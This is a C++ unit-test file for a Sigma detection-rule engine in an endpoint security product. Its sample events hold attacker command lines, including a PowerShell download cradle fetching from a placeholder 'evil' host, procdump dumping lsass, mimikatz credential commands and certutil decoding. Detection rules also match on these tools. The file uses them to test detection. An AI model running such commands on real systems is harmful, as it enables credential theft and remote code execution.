// Bastion Endpoint Security - Sigma engine unit tests (portable, no framework).
#include <cstdio>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <map>
#include <sstream>
#include <string>

#include <yaml-cpp/yaml.h>

#include <algorithm>
#include <set>

#include "../src/common/text.h"
#include "../src/sigma/sigma.h"

using namespace bastion;
using namespace bastion::sigma;

static int g_failures = 0;
static int g_checks = 0;

#define CHECK(cond)                                                                 \
    do {                                                                            \
        ++g_checks;                                                                 \
        if (!(cond)) {                                                              \
            ++g_failures;                                                           \
            std::fprintf(stderr, "%s:%d: CHECK failed: %s\n", __FILE__, __LINE__, #cond); \
        }                                                                           \
    } while (0)

class TestEvent : public IEvent {
public:
    TestEvent& Set(Field f, const std::string& v) {
        values_[f] = text::Widen(v);
        return *this;
    }
    const std::wstring* Get(Field f) const override {
        ++gets_[f];
        auto it = values_.find(f);
        return it == values_.end() ? nullptr : &it->second;
    }
    int Gets(Field f) const {
        auto it = gets_.find(f);
        return it == gets_.end() ? 0 : it->second;
    }

private:
    std::map<Field, std::wstring> values_;
    mutable std::map<Field, int> gets_;
};

static std::string Rule(const std::string& detection, const std::string& extra = "") {
    return "title: Test\nid: test-1\nlevel: high\nlogsource:\n  category: process_creation\n  product: windows\n" +
           extra + "detection:\n" + detection;
}

static bool Matches(const std::string& yaml, const TestEvent& ev) {
    RuleSet rs;
    size_t n = rs.AddYaml(yaml, "inline");
    if (n != 1) {
        for (const auto& r : rs.Rules()) std::fprintf(stderr, "  rule error: %s\n", r->error.c_str());
        return false;
    }
    return !rs.Evaluate(ev).empty();
}

static std::string RuleError(const std::string& yaml) {
    RuleSet rs;
    rs.AddYaml(yaml, "inline");
    return rs.Rules().empty() ? "" : rs.Rules()[0]->error;
}

static void TestBasicModifiers() {
    TestEvent ev;
    ev.Set(Field::Image, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
        .Set(Field::CommandLine, "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA")
        .Set(Field::ParentImage, "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE");

    CHECK(Matches(Rule("  sel:\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    Image|endswith: '\\POWERSHELL.EXE'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    Image|endswith: '\\cmd.exe'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains: ' -encodedcommand '\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    Image|startswith: 'c:\\windows\\'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    Image: 'powershell.exe'\n  condition: sel\n"), ev));
    // list values are OR
    CHECK(Matches(Rule("  sel:\n    Image|endswith:\n      - '\\cmd.exe'\n      - '\\powershell.exe'\n  condition: sel\n"), ev));
    // |all requires every value
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains|all:\n      - '-nop'\n      - 'hidden'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|contains|all:\n      - '-nop'\n      - 'bypass'\n  condition: sel\n"), ev));
    // cased
    CHECK(!Matches(Rule("  sel:\n    CommandLine|contains|cased: 'hidden'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains|cased: 'Hidden'\n  condition: sel\n"), ev));
    // map keys are AND
    CHECK(Matches(Rule("  sel:\n    ParentImage|endswith: '\\winword.exe'\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    ParentImage|endswith: '\\excel.exe'\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"), ev));
}

static void TestWildcards() {
    TestEvent ev;
    ev.Set(Field::CommandLine, "rundll32.exe C:\\Users\\bob\\AppData\\Local\\Temp\\x.dll,Start");
    CHECK(Matches(Rule("  sel:\n    CommandLine: 'rundll32.exe *\\Temp\\\\*.dll,*'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine: '*\\appdata\\local\\temp\\\\?.dll*'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine: '*\\appdata\\local\\temp\\\\??.dll*'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains: 'Temp\\\\*.dll'\n  condition: sel\n"), ev));
    // escaped wildcard is literal
    TestEvent star;
    star.Set(Field::CommandLine, "dir *.txt");
    CHECK(Matches(Rule("  sel:\n    CommandLine|endswith: '\\*.txt'\n  condition: sel\n"), star));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|endswith: '\\*.txt'\n  condition: sel\n"), ev));
    // '*' alone matches any present value
    CHECK(Matches(Rule("  sel:\n    CommandLine: '*'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    ParentCommandLine: '*'\n  condition: sel\n"), ev));
}

static void TestConditions() {
    TestEvent ev;
    ev.Set(Field::Image, "C:\\Windows\\System32\\cmd.exe").Set(Field::CommandLine, "cmd /c whoami /all")
        .Set(Field::ParentImage, "C:\\Windows\\explorer.exe");
    const std::string sels =
        "  selection_img:\n    Image|endswith: '\\cmd.exe'\n"
        "  selection_cli:\n    CommandLine|contains: 'whoami'\n"
        "  filter_parent:\n    ParentImage|endswith: '\\explorer.exe'\n";
    CHECK(Matches(Rule(sels + "  condition: selection_img and selection_cli\n"), ev));
    CHECK(!Matches(Rule(sels + "  condition: selection_img and not filter_parent\n"), ev));
    CHECK(Matches(Rule(sels + "  condition: all of selection_*\n"), ev));
    CHECK(Matches(Rule(sels + "  condition: 1 of selection_* and filter_parent\n"), ev));
    CHECK(!RuleError(Rule(sels + "  condition: selection_img and missing\n")).empty());
    CHECK(Matches(Rule(sels + "  condition: all of them\n"), ev));
    CHECK(Matches(Rule(sels + "  condition: not (selection_img and not selection_cli)\n"), ev));
    CHECK(!RuleError(Rule(sels + "  condition:\n    - selection_img and filter_parent\n    - nope\n")).empty());
    // list of conditions is OR (valid one)
    CHECK(Matches(Rule(sels + "  condition:\n    - selection_cli and not filter_parent\n    - all of them\n"), ev));
    // 'them' excludes underscore-prefixed selections
    const std::string sels2 = "  sel:\n    Image|endswith: '\\cmd.exe'\n  _helper:\n    Image|endswith: '\\nope.exe'\n";
    CHECK(Matches(Rule(sels2 + "  condition: all of them\n"), ev));
}

static void TestListOfMaps() {
    TestEvent ev;
    ev.Set(Field::Image, "C:\\tools\\procdump64.exe").Set(Field::CommandLine, "procdump64.exe -ma lsass.exe out.dmp");
    std::string d =
        "  sel:\n"
        "    - Image|endswith: '\\procdump.exe'\n"
        "    - Image|endswith: '\\procdump64.exe'\n"
        "      CommandLine|contains: ' lsass'\n"
        "  condition: sel\n";
    CHECK(Matches(Rule(d), ev));
    TestEvent ev2;
    ev2.Set(Field::Image, "C:\\tools\\procdump64.exe").Set(Field::CommandLine, "procdump64.exe -ma notepad.exe");
    CHECK(!Matches(Rule(d), ev2));
}

static void TestEncodings() {
    // "IEX (New-Object" encoded as UTF-16LE base64 at an arbitrary offset.
    std::wstring payload = L"$x=1;IEX (New-Object Net.WebClient).DownloadString('http://evil')";
    std::string b64 = text::Base64Encode(text::ToUtf16LEBytes(payload));
    TestEvent ev;
    ev.Set(Field::CommandLine, "powershell -enc " + b64);
    CHECK(Matches(Rule("  sel:\n    CommandLine|wide|base64offset|contains: 'IEX (New-Object'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|wide|base64offset|contains: 'Invoke-Mimikatz'\n  condition: sel\n"), ev));
    // plain base64
    TestEvent ev2;
    ev2.Set(Field::CommandLine, "echo " + text::Base64Encode(text::ToUtf8Bytes(L"whoami")) + " | base64 -d");
    CHECK(Matches(Rule("  sel:\n    CommandLine|base64|contains: 'whoami'\n  condition: sel\n"), ev2));
    // all three base64offset alignments
    for (int pad = 0; pad < 3; ++pad) {
        std::string prefix(static_cast<size_t>(pad), 'A');
        TestEvent e;
        e.Set(Field::CommandLine,
              "x " + text::Base64Encode(text::ToUtf8Bytes(text::Widen(prefix + "http://bad.example/payload"))));
        CHECK(Matches(Rule("  sel:\n    CommandLine|base64offset|contains: 'http://'\n  condition: sel\n"), e));
    }
}

static void TestWindash() {
    std::string r = Rule("  sel:\n    CommandLine|windash|contains: ' -decode '\n  condition: sel\n");
    TestEvent a, b, c, d;
    a.Set(Field::CommandLine, "certutil -decode a.b64 a.exe");
    b.Set(Field::CommandLine, "certutil /decode a.b64 a.exe");
    c.Set(Field::CommandLine, "certutil \xE2\x80\x93" "decode a.b64 a.exe");  // en dash
    d.Set(Field::CommandLine, "certutil decode a.b64 a.exe");
    CHECK(Matches(r, a));
    CHECK(Matches(r, b));
    CHECK(Matches(r, c));
    CHECK(!Matches(r, d));
}

static void TestRegexNullExists() {
    TestEvent ev;
    ev.Set(Field::CommandLine, "cmd.exe /c ping 127.0.0.1 -n 5").Set(Field::OriginalFileName, "");
    CHECK(Matches(Rule("  sel:\n    CommandLine|re: 'ping\\s+\\d+\\.\\d+\\.\\d+\\.\\d+'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|re: '^PING'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|re|i: 'PING'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|re: '(?i)CMD\\.EXE'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    OriginalFileName: null\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    ParentImage: null\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine: null\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|exists: true\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    ParentImage|exists: false\n  condition: sel\n"), ev));
    TestEvent num;
    num.Set(Field::ProcessId, "4").Set(Field::ParentProcessId, "4");
    CHECK(Matches(Rule("  sel:\n    ProcessId|lt: 10\n  condition: sel\n"), num));
    CHECK(!Matches(Rule("  sel:\n    ProcessId|gt: 10\n  condition: sel\n"), num));
    CHECK(Matches(Rule("  sel:\n    ProcessId|fieldref: ParentProcessId\n  condition: sel\n"), num));
}

static void TestKeywords() {
    TestEvent ev;
    ev.Set(Field::CommandLine, "mimikatz.exe \"sekurlsa::logonpasswords\" exit");
    CHECK(Matches(Rule("  keywords:\n    - 'sekurlsa::'\n    - 'kerberos::'\n  condition: keywords\n"), ev));
    CHECK(!Matches(Rule("  keywords:\n    - 'lsadump::'\n  condition: keywords\n"), ev));
}

static void TestUnsupported() {
    CHECK(!RuleError("title: x\nlogsource:\n  category: network_connection\n  product: windows\ndetection:\n  sel:\n    Image: a\n  condition: sel\n").empty());
    CHECK(!RuleError(Rule("  sel:\n    TargetFilename: a\n  condition: sel\n")).empty());
    CHECK(!RuleError(Rule("  sel:\n    Image|cidr: 10.0.0.0/8\n  condition: sel\n")).empty());
    CHECK(!RuleError(Rule("  sel:\n    Image: a\n  condition: sel | count() > 5\n")).empty());
    CHECK(!RuleError("title: [broken\n").empty());
    CHECK(RuleError(Rule("  sel:\n    Image: a\n  condition: sel\n")).empty());
}

static void TestLazyFields() {
    // A rule whose first selection fails must not fetch Hashes.
    TestEvent ev;
    ev.Set(Field::Image, "C:\\a.exe").Set(Field::Hashes, "SHA256=AA");
    RuleSet rs;
    rs.AddYaml(Rule("  a:\n    Image|endswith: '\\b.exe'\n  h:\n    Hashes|contains: 'SHA256=AA'\n  condition: a and h\n"), "x");
    CHECK(rs.Evaluate(ev).empty());
    CHECK(ev.Gets(Field::Hashes) == 0);
    CHECK(ev.Gets(Field::Image) == 1);
}

static void TestMetadataAndDisable() {
    RuleSet rs;
    rs.AddYaml(Rule("  sel:\n    Image|endswith: '\\a.exe'\n  condition: sel\n",
                    "tags:\n  - attack.execution\n  - attack.t1059\n"),
               "x.yml");
    CHECK(rs.Rules().size() == 1);
    CHECK(rs.Rules()[0]->level == Level::High);
    CHECK(rs.Rules()[0]->tags.size() == 2);
    TestEvent ev;
    ev.Set(Field::Image, "C:\\a.exe");
    CHECK(rs.Evaluate(ev).size() == 1);
    rs.SetDisabled({"test-1"});
    CHECK(rs.Evaluate(ev).empty());
}

static void TestShippedRules(const std::filesystem::path& dir) {
    if (!std::filesystem::exists(dir)) {
        std::fprintf(stderr, "rules dir %s not found, skipping\n", dir.string().c_str());
        return;
    }
    size_t files = 0, supported = 0;
    for (const auto& entry : std::filesystem::recursive_directory_iterator(dir)) {
        auto ext = entry.path().extension().string();
        if (ext != ".yml" && ext != ".yaml") continue;
        std::ifstream in(entry.path(), std::ios::binary);
        std::stringstream ss;
        ss << in.rdbuf();
        RuleSet rs;
        size_t n = rs.AddYaml(ss.str(), entry.path().filename().string());
        ++files;
        supported += n;
        for (const auto& r : rs.Rules()) {
            if (!r->supported) {
                ++g_failures;
                std::fprintf(stderr, "shipped rule %s unsupported: %s\n", entry.path().string().c_str(), r->error.c_str());
            }
            if (r->id.find(':') != std::string::npos) {
                ++g_failures;
                std::fprintf(stderr, "shipped rule %s has no id\n", entry.path().string().c_str());
            }
        }
        ++g_checks;
    }
    std::printf("shipped sigma rules: %zu files, %zu supported\n", files, supported);
}


// Evaluates every sample event against the full shipped rule set and checks
// that exactly the expected rule ids fire (catches false positives too).
static void TestSamples(const std::filesystem::path& rulesDir, const std::filesystem::path& samplesFile) {
    RuleSet rs;
    for (const auto& entry : std::filesystem::recursive_directory_iterator(rulesDir)) {
        auto ext = entry.path().extension().string();
        if (ext != ".yml" && ext != ".yaml") continue;
        std::ifstream in(entry.path(), std::ios::binary);
        std::stringstream ss;
        ss << in.rdbuf();
        rs.AddYaml(ss.str(), entry.path().filename().string());
    }
    YAML::Node samples = YAML::LoadFile(samplesFile.string());
    size_t count = 0;
    std::set<std::string> fired;
    for (const auto& sample : samples) {
        ++count;
        TestEvent ev;
        for (const auto& kv : sample["event"]) {
            auto f = FieldFromName(kv.first.Scalar());
            if (!f) {
                ++g_failures;
                std::fprintf(stderr, "sample '%s': unknown field %s\n", sample["name"].Scalar().c_str(),
                             kv.first.Scalar().c_str());
                continue;
            }
            ev.Set(*f, kv.second.Scalar());
        }
        std::set<std::string> expected, actual;
        for (const auto& id : sample["expect"]) expected.insert(id.Scalar());
        for (const auto& m : rs.Evaluate(ev)) {
            actual.insert(m.rule->id);
            fired.insert(m.rule->id);
        }
        ++g_checks;
        if (expected != actual) {
            ++g_failures;
            std::fprintf(stderr, "sample '%s': expected {", sample["name"].Scalar().c_str());
            for (const auto& e : expected) std::fprintf(stderr, " %s", e.c_str());
            std::fprintf(stderr, " } got {");
            for (const auto& a : actual) {
                const RuleInfo* info = nullptr;
                for (const auto& r : rs.Rules())
                    if (r->id == a) info = r.get();
                std::fprintf(stderr, " %s (%s)", a.c_str(), info ? info->title.c_str() : "?");
            }
            std::fprintf(stderr, " }\n");
        }
    }
    // Every shipped rule must be exercised by at least one sample.
    for (const auto& r : rs.Rules()) {
        ++g_checks;
        if (r->supported && !fired.count(r->id)) {
            ++g_failures;
            std::fprintf(stderr, "rule '%s' has no positive sample\n", r->title.c_str());
        }
    }
    std::printf("sigma samples: %zu evaluated\n", count);
}

int main(int argc, char** argv) {
    TestBasicModifiers();
    TestWildcards();
    TestConditions();
    TestListOfMaps();
    TestEncodings();
    TestWindash();
    TestRegexNullExists();
    TestKeywords();
    TestUnsupported();
    TestLazyFields();
    TestMetadataAndDisable();
    if (argc > 1) TestShippedRules(argv[1]);
    if (argc > 2) TestSamples(argv[1], argv[2]);
    std::printf("%d checks, %d failures\n", g_checks, g_failures);
    return g_failures == 0 ? 0 : 1;
}
